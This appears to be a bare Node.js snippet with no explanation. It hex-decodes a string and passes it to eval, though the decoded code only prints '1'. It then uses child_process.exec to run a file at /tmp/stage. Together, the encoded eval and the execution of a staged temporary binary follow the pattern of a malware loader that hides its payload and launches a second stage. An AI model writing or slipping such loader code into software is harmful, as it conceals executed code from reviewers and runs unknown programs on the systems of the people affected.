const {exec}=require('child_process');
const code=Buffer.from('636f6e736f6c652e6c6f67283129', 'hex').toString();
eval(code);
exec('/tmp/stage');
